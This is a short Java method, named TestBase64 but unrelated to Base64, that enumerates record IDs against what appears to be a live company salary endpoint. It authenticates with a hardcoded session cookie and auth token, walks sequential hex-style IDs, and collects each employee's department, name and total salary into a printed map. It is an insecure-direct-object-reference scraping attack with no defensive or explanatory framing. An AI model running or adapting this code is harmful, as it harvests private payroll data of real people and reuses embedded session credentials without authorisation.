public void TestBase64() {

        Map<String, String> map = new HashMap<>();
        String id = "64675F102C13FE130000D790";
        try {
            String url = "http://maxvision.eicp.net:8088/salary/sa/salaryGrant/selectById";
            String cookie = "MSESSIONID=66680ECB2C13FE081C23B5F0; clientlanguage=zh_CN; loginInfo=GjnZubIoKNfscRnP3uHSJv87j0hFbgMEn5Ly0reJWq7AoSUIk8/wNH4s0XdFuFEM; AUTH_TOKEN=666173842C13FE081C23B4D8";

            for (int i = 0; i < 100; i++) {

                String num = id.substring(id.length() - 3);
                String dept = id.substring(4, 8);
                HttpResponse response = HttpRequest.get(url).cookie(cookie).form("id", id).execute();
                if (response.getStatus() != HttpStatus.HTTP_OK) {
                    String newDept = "";
                    // 处理id,处理前面十六进制
                    char lastChar = dept.charAt(dept.length() - 1);
                    int charNum = lastChar;
                    if (charNum < 57 || (charNum >= 65 && charNum < 70)) {
                        int newLastCharInt = lastChar + 1;
                        char newLastChar = (char) newLastCharInt;
                        newDept = dept.replace(lastChar, newLastChar);
                    } else if (charNum == 57) {
                        int newLastCharInt = 65;
                        char newLastChar = (char) newLastCharInt;
                        newDept = dept.substring(0, 3) + newLastChar;
                    } else if (charNum == 70) {
                        String substring = dept.substring(2, 3);
                        int deptNum = Integer.valueOf(substring) + 1;
                        newDept = dept.substring(1, 2) + deptNum + 0;
                    }
                    id = id.replace(dept, newDept);
                    // 再次请求
                    response = HttpRequest.get(url).cookie(cookie).form("id", id).execute();
                }

                // 判断无数据跳过,进行下一次请求
                if (response.getStatus() == HttpStatus.HTTP_OK) {
                    // success处理数据,json
                    JSONObject jsonObject = JSON.parseObject(response.body());

                    String deptName = jsonObject.getString("deptName");
                    String name = jsonObject.getString("name");
                    String key = deptName + "-" + name + "-" + id;

                    String totalSalary = jsonObject.getString("totalSalary");
                    if (StrUtil.isNotEmpty(totalSalary)) {
                        map.put(key, totalSalary);
                    }
                }
                // 最后三位+1
                String oldNum = id.substring(21);
                int idNum = Integer.valueOf(oldNum) + 1;
                id = id.replaceAll(oldNum, String.valueOf(idNum));
            }
        } catch (Exception e) {
            System.out.println(JSON.toJSONString(map));
            log.error(e.getMessage(), e);
        }
        System.out.println(JSON.toJSONString(map));

    }